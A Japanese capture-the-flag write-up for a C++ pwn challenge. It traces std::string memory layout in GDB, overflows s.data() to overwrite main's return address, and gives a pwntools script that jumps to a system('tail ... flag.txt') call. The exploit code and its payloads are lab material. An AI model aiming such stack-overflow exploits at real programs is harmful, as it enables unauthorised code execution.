# c++ pwn: string allocation

ごめんなさい、今回はたぶんホントにズルしました。

## 問題

2通りの方法でクラッシュさせよう!

```cpp
void win(int sig) {
    switch (sig) {
        case SIGSEGV: system("head -c 20  flag.txt"); break;
        case SIGABRT: system("tail -c +21 flag.txt"); break;
        default: std::cout << "wtf?"; break;
    }

    exit(0);
}

int main(void) {
    signal(SIGSEGV,win);
    signal(SIGABRT,win);
    std::cout << "input (1/3)" << '\n';
    std::string s;
    std::getline(std::cin, s);
    std::cout << "input (2/3)" << '\n';
    std::cin >> s.data();
    std::cin.ignore();
    std::cout << "input (3/3)" << '\n';
    std::string s2;
    std::getline(std::cin, s2);
}
```

## 概要

1回目の入力で、`std::string`型の`s`に1行入力します。

2回目の入力で、`s`のデータ部`s.data()`に入力します。

3回目の入力で、`s2`に1行入力します。

この過程で、`SIGSEGV`と`SIGABRT`の2種類のいずれかのシグナルを発生させることができたら、それぞれフラグの前半と後半を得ることができるようです。

## 解法

`std::string`についても全く知らないので調べてみました。すると、

- `std::string`（実体は`std::basic_string<char>`）は、連続した`char`配列を管理するクラスであること
- 本体には文字列へのポインタ、長さ、確保済み容量をもつこと
- 文字列が短いときはポインタを使わず本体の内部に直接文字列もつこと

がわかりました。

しかし、本体の内部構造については処理系によって異なるらしいです。

そこで、今回もGDBで調査してみることにしました。

デバッグシンボルが欲しいので、`-g`をつけてコンパイルしなおし、main関数の終了直前にブレイクポイントを仕掛けて実行し調査してみます。

※`-g`をつけても実行コードは変わらないはず・・・
```
$ g++ -g chal.cpp -o chal2 -no-pie -fno-stack-protector -std=c++17
$ gdb chal2
(gdb) b 30
Breakpoint 1 at 0x40142f: file chal.cpp, line 30.
(gdb) r
input (1/3)
baum
input (2/3)
roll
input (3/3)
1234

Breakpoint 1, main () at chal.cpp:30
30      }
(gdb) p &s
$1 = (std::string *) 0x7fffffffdc60
(gdb) p s.data()
$2 = 0x7fffffffdc70 "roll"
(gdb) p &s2
$3 = (std::string *) 0x7fffffffdc40
(gdb) p $rbp
$4 = (void *) 0x7fffffffdc90
(gdb) p $rsp
$5 = (void *) 0x7fffffffdc40
(gdb) x/12gx $rsp
0x7fffffffdc40: 0x00007fffffffdc50      0x0000000000000004
0x7fffffffdc50: 0x0000000034333231      0x0000000000000000
0x7fffffffdc60: 0x00007fffffffdc70      0x0000000000000004
0x7fffffffdc70: 0x000000006c6c6f72      0x0000000000000000
0x7fffffffdc80: 0x0000000000000000      0x00007fffffffddb8
0x7fffffffdc90: 0x00007fffffffdd30      0x00007ffff782a1ca
```

| |0|1|2|3|4|5|6|7|8|9|a|b|c|d|e|f|
|-|-|-|-|-|-|-|-|-|-|-|-|-|-|-|-|-|
|20|SP|!|"|#|$|%|&|'|(|)|*|+|,|-|.|/|
|30|0|1|2|3|4|5|6|7|8|9|:|;|<|=|>|?|
|40|@|A|B|C|D|E|F|G|H|I|J|K|L|M|N|O|
|50|P|Q|R|S|T|U|V|W|X|Y|Z| [ | \\ | ] | ^ | _ |
|60|`|a|b|c|d|e|f|g|h|i|j|k|l|m|n|o|
|70|p|q|r|s|t|u|v|w|x|y|z| { | \| | } | ~ |DEL|

これを見ると、`0x7fffffffdc40`に`s2`の本体が、`0x7fffffffdc60`に`s`の本体が配置されていて、それぞれ内部の`0x7fffffffdc50`と`0x7fffffffdc70`にデータをもち、ポインタもこれを指していることがわかります。

次に、1回目の入力を17文字にしてみます。

```
input (1/3)
baaaaaaaaaaaaaaum
input (2/3)
roll
input (3/3)
1234

Breakpoint 1, main () at chal.cpp:30
30      }
(gdb) x/12gx $rsp
0x7fffffffdc40: 0x00007fffffffdc50      0x0000000000000004
0x7fffffffdc50: 0x0000000034333231      0x0000000000000000
0x7fffffffdc60: 0x00000000004172b0      0x0000000000000011
0x7fffffffdc70: 0x000000000000001e      0x0061616161616161
0x7fffffffdc80: 0x0000000000000000      0x00007fffffffddb8
0x7fffffffdc90: 0x00007fffffffdd30      0x00007ffff782a1ca
(gdb) x/s 0x4172b0
0x4172b0:       "roll"
(gdb) x/3gx 0x4172b0
0x4172b0:       0x616161006c6c6f72      0x7561616161616161
0x4172c0:       0x000000000000006d
```

`s`のデータ部が`0x4172b0`に配置されていて、ポインタがこれを指していますね。

そして、"baaaaaaaaaaaaaaum"の上から"roll"で上書きされている様子がよくわかります。

### Step1. SIGSEGVを発生させる

SIGSEGVは、不正なメモリアクセスをしたときなどによくみられるシグナルです。

C言語を始めた頃、
```
Segmentation fault (core dumped)
```
という実行時エラーは誰もが見たことがあると思いますが、アイツです。

さて、1回目の入力が短いとき、内部にデータをもつのは前に見たとおりですが、2回目の入力は`s.data()`に直接ぶちこんでいます。

よって、BOF(Buffer OverFlow)できそうです。

しかも、`-fno-stack-protector`なので、これを使ってmain関数のリターンアドレスを書き換えることができそうな気がします。

先ほどの調査結果を見ると、リターンアドレスは`s.data()`より40バイト分上位にありますね。（※ベースポインタの位置に退避ベースポインタ、その上にリターンアドレスがある。）

書き換えられるか試してみましょう。

```
input (1/3)
x
input (2/3)
aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaABCDEFGHIJKLMN
input (3/3)
y

Breakpoint 1, main () at chal.cpp:30
30      }
(gdb) x/12gx $rsp
0x7fffffffdc40: 0x00007fffffffdc50      0x0000000000000001
0x7fffffffdc50: 0x0000000000000079      0x0000000000000000
0x7fffffffdc60: 0x00007fffffffdc70      0x0000000000000001
0x7fffffffdc70: 0x6161616161616161      0x6161616161616161
0x7fffffffdc80: 0x6161616161616161      0x6161616161616161
0x7fffffffdc90: 0x6161616161616161      0x4847464544434241
```
ちゃんと書き換えられているようです。

よって、下記のように入力すると、main関数終了時に`0x6161616161616161`に飛んでしまうので、SIGSEGVを発生させることができます。

```
input (1/3)
a
input (2/3)
aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa
input (3/3)
a
Alpaca{FAKE-FLAG-CON
```

### Step2. SIGABRTを発生させる(？)

SIGABRTは、ヒープの管理情報が破損した状態でmalloc()やfree()が行われたときに発生するのだそうです。

しかし、今回の問題でどうすればそれが起こるのかは私にはどうしてもわかりませんでした。

なので、ここでズルしました。

先ほど、main関数のリターンアドレスを書き換えられることを確認しました。

ということは、シグナルを無視してフラグの後半出力部分
```cpp
system("tail -c +21 flag.txt");
```
のところに飛ばしてしまえばいいのではないでしょうか？（`-no-pie`ですし。）

win関数（アセンブリだとなぜか<_Z3wini>になっている）の2回目のsystem関数呼び出しの部分を見ると、
```
  4012e2:	48 8d 05 30 0d 00 00 	lea    0xd30(%rip),%rax    # 文字列"tail -c +21 flag.txt"のアドレス0x402019をRAXレジスタに入れる
  4012e9:	48 89 c7             	mov    %rax,%rdi           # RAXの内容を第一引数のRDIレジスタにコピーする
  4012ec:	e8 3f fe ff ff       	call   401130 <system@plt> # system関数を呼び出す
```
となっています。

この`0x4012e2`に飛ばせば、フラグの後半部分が出るかもしれません。

```py
from pwn import *

p = remote("localhost", 1337)
#p = remote("34.170.146.252", 31239)

print(p.readline())
p.sendline(b'a')
print(p.readline())
p.sendline(b'a'*40 + p64(0x4012e2)[:7])
print(p.readline())
p.sendline(b'a')
print(p.readline())
```
```
b'input (1/3)\n'
b'input (2/3)\n'
b'input (3/3)\n'
b'NECT-TO-REMOTE-PLS!}\n'
```

どうやらうまくいったようです。

あとは本番環境で同様に実施し、前半部分と後半部分を結合して提出すればOKです。

## その他

これ、本当にSIGABRTを起こしてフラグの後半部分を取る方法もあるのでしょうか？

他の方のWriteupも待ちつつ、引き続きいろいろ試してみたいと思います。
